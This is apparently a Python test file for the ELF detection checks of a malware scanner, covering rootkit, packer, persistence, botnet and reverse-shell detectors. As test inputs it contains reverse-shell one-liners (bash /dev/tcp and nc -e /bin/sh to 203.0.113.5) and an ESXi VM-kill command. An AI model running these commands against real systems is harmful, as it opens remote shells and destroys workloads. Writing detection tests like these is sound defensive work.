"""Model-level tests for the ELF family (catalog 8.5)."""

from __future__ import annotations

from collections.abc import Callable
from typing import Any

from malscope.checks.elf import (
    elf_001_rwx_segment as e001,
)
from malscope.checks.elf import (
    elf_002_section_headers as e002,
)
from malscope.checks.elf import (
    elf_003_upx_packer as e003,
)
from malscope.checks.elf import (
    elf_004_ld_preload_rootkit as e004,
)
from malscope.checks.elf import (
    elf_005_persistence_strings as e005,
)
from malscope.checks.elf import (
    elf_006_botnet_miner_esxi as e006,
)
from malscope.checks.elf import (
    elf_007_reverse_shell as e007,
)
from malscope.core.check import CheckOutcome
from malscope.core.enums import CheckStatus
from malscope.core.filetypes import FileType
from malscope.core.modelkeys import ELF, TEXT
from malscope.core.parsed import ElfModel, ElfSegment, TextView
from malscope.testing import make_check_context

F = FileType
HIT, PASSED = CheckStatus.HIT, CheckStatus.PASSED
LOAD_RX = ElfSegment(1, 5, 0, 0x1000, 0x1000)


def elf(**kw: Any) -> ElfModel:
    base: dict[str, Any] = dict(
        is_64bit=True,
        machine=62,
        e_type=2,
        segments=(LOAD_RX,),
        section_names=(".text",),
        section_count=10,
        interpreter=None,
        needed=(),
        rpath=(),
        dynsym=(),
        has_exec_stack=False,
        shoff=0x800,
        shentsize=64,
        shstrndx=9,
    )
    base.update(kw)
    return ElfModel(**base)


def run(
    fn: Callable[..., CheckOutcome],
    model: ElfModel | None,
    body: str = "",
    data: bytes = b"\x00" * 0x1000,
    real: FileType = F.ELF,
) -> CheckOutcome:
    models: dict[Any, Any] = {TEXT: TextView(text=body)}
    if model is not None:
        models[ELF] = model
    spec = fn.__malscope_spec__  # type: ignore[attr-defined]
    return fn(make_check_context(real, data, models=models, check_id=spec.id))


def test_elf001() -> None:
    assert run(e001.elf_rwx_segment, elf(segments=(ElfSegment(1, 7, 0, 10, 10),))).status is HIT
    assert run(e001.elf_rwx_segment, elf(has_exec_stack=True)).status is HIT
    assert run(e001.elf_rwx_segment, elf()).status is PASSED


def test_elf002() -> None:
    assert run(e002.elf_section_headers, elf(section_count=0, shoff=0)).status is HIT
    assert (
        run(e002.elf_section_headers, elf(shoff=0x1000 - 640)).status is PASSED
    )  # ends exactly at EOF
    assert run(e002.elf_section_headers, elf(shoff=0x1000 - 639)).status is HIT
    assert run(e002.elf_section_headers, elf(shstrndx=10)).status is HIT
    assert run(e002.elf_section_headers, elf()).status is PASSED


def test_elf003() -> None:
    data = b"\x00" * 0xEC + b"UPX!" + b"\x00" * 0x200
    assert run(e003.elf_upx_packer, elf(), data=data).status is HIT
    # l_info heuristic: after 64-byte header + 1 phdr (56) -> offset 120
    linfo = bytearray(b"\x00" * 0x400)
    linfo[120 + 10], linfo[120 + 11] = 13, 22
    assert run(e003.elf_upx_packer, elf(), data=bytes(linfo)).status is HIT
    assert run(e003.elf_upx_packer, elf()).status is PASSED


def test_elf004() -> None:
    so = elf(e_type=3, dynsym_exports=("readdir", "fopen", "accept"), dynsym_imports=("dlsym",))
    assert run(e004.elf_ld_preload_rootkit, so).status is HIT
    two = elf(e_type=3, dynsym_exports=("readdir", "fopen"), dynsym_imports=("dlsym",))
    assert run(e004.elf_ld_preload_rootkit, two).status is PASSED
    assert run(e004.elf_ld_preload_rootkit, elf(), body="/etc/ld.so.preload").status is HIT


def test_elf005_boundary_and_alignment() -> None:
    one = run(e005.elf_persistence_strings, None, body="/etc/rc.local")
    assert one.status is PASSED
    two = run(e005.elf_persistence_strings, None, body="/etc/cron.d/x\nchattr +i /tmp/a")
    assert two.status is HIT
    assert "STR_PERSIST_12" in {e.pattern_id for e in two.drafts[0].evidence}


def test_elf006_classes() -> None:
    assert run(e006.elf_botnet_miner_esxi, None, body="/bin/busybox MIRAI").status is HIT
    assert run(e006.elf_botnet_miner_esxi, None, body="/bin/busybox").status is PASSED
    assert run(e006.elf_botnet_miner_esxi, None, body="esxcli vm process kill x.vmdk").status is HIT
    assert run(e006.elf_botnet_miner_esxi, None, body="udpplainflood").status is PASSED


def test_elf007() -> None:
    assert (
        run(e007.elf_reverse_shell, None, body="bash -i >& /dev/tcp/203.0.113.5/4444 0>&1").status
        is HIT
    )
    imp = elf(dynsym_imports=("socket", "connect", "dup2", "execve"))
    assert run(e007.elf_reverse_shell, imp, body="/bin/sh").status is HIT
    assert run(e007.elf_reverse_shell, imp, body="").status is PASSED
    assert (
        run(e007.elf_reverse_shell, None, body="nc -e /bin/sh 203.0.113.5 80", real=F.SH).status
        is HIT
    )
